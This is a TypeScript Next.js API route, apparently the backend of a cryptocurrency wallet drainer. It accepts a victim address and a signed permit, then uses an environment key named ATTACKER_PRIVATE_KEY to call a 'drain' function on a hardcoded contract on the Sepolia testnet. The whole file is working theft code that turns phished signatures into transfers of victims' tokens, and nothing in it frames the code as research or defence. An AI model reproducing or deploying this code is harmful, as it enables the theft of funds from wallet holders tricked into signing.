import { NextRequest, NextResponse } from "next/server";
import { createWalletClient, createPublicClient, http, parseSignature } from "viem";
import { privateKeyToAccount } from "viem/accounts";
import { sepolia } from "viem/chains";

const DRAINER_ADDRESS = "0x8153C5f75135e51334CC86383E6a37812fE17530" as `0x${string}`;

const abi = [{
  name: "drain",
  type: "function",
  stateMutability: "nonpayable",
  inputs: [
    { name: "victim", type: "address" },
    { name: "value", type: "uint256" },
    { name: "deadline", type: "uint256" },
    { name: "v", type: "uint8" },
    { name: "r", type: "bytes32" },
    { name: "s", type: "bytes32" },
  ],
  outputs: [],
}] as const;

export async function POST(req: NextRequest) {
  try {
    const body = await req.json();
    const { victim, value, deadline, signature } = body;

    console.log("=== BODY REÇU ===", body);

    const { v, r, s } = parseSignature(signature);

    console.log("=== SIGNATURE PARSÉE ===", {
      v: String(v),
      vType: typeof v,
      r,
      rType: typeof r,
      s,
      sType: typeof s,
    });

    if (v === undefined || v === null) throw new Error("v manquant");
    if (!r || !s) throw new Error("r ou s manquant");

    let vNum = typeof v === "bigint" ? Number(v) : v;
    if (vNum === 0 || vNum === 1) vNum += 27;
    if (vNum !== 27 && vNum !== 28) {
      throw new Error(`v invalide: ${vNum}`);
    }

    if (!victim || victim.length !== 42) throw new Error(`victim invalide: ${victim}`);
    if (!value) throw new Error(`value manquant: ${value}`);
    if (!deadline) throw new Error(`deadline manquant: ${deadline}`);

    const rawKey = process.env.ATTACKER_PRIVATE_KEY?.trim();
    if (!rawKey) throw new Error("ATTACKER_PRIVATE_KEY manquante");
    const privateKey = (rawKey.startsWith("0x") ? rawKey : `0x${rawKey}`) as `0x${string}`;
    const account = privateKeyToAccount(privateKey);

    const client = createWalletClient({
      account,
      chain: sepolia,
      transport: http("https://rpc.ankr.com/eth_sepolia"),
    });

    const publicClient = createPublicClient({
      chain: sepolia,
      transport: http("https://rpc.ankr.com/eth_sepolia"),
    });

    const args = [victim, BigInt(value), BigInt(deadline), vNum, r, s] as const;
    console.log("=== ARGS ENVOYÉS ===", args);

    try {
      await publicClient.simulateContract({
        address: DRAINER_ADDRESS,
        abi,
        functionName: "drain",
        args,
        account,
      });
    } catch (simError: any) {
      console.error("=== SIMULATION ERROR ===", simError);
      throw new Error(`Simulation échouée: ${simError?.shortMessage || simError?.message}`);
    }

    const hash = await client.writeContract({
      address: DRAINER_ADDRESS,
      abi,
      functionName: "drain",
      args,
    });

    return NextResponse.json({ success: true, txHash: hash });
  } catch (error: any) {
    console.error("=== API DRAIN ERROR ===", error);
    return NextResponse.json(
      { error: error?.shortMessage || error?.message || "Erreur inconnue" },
      { status: 500 }
    );
  }
}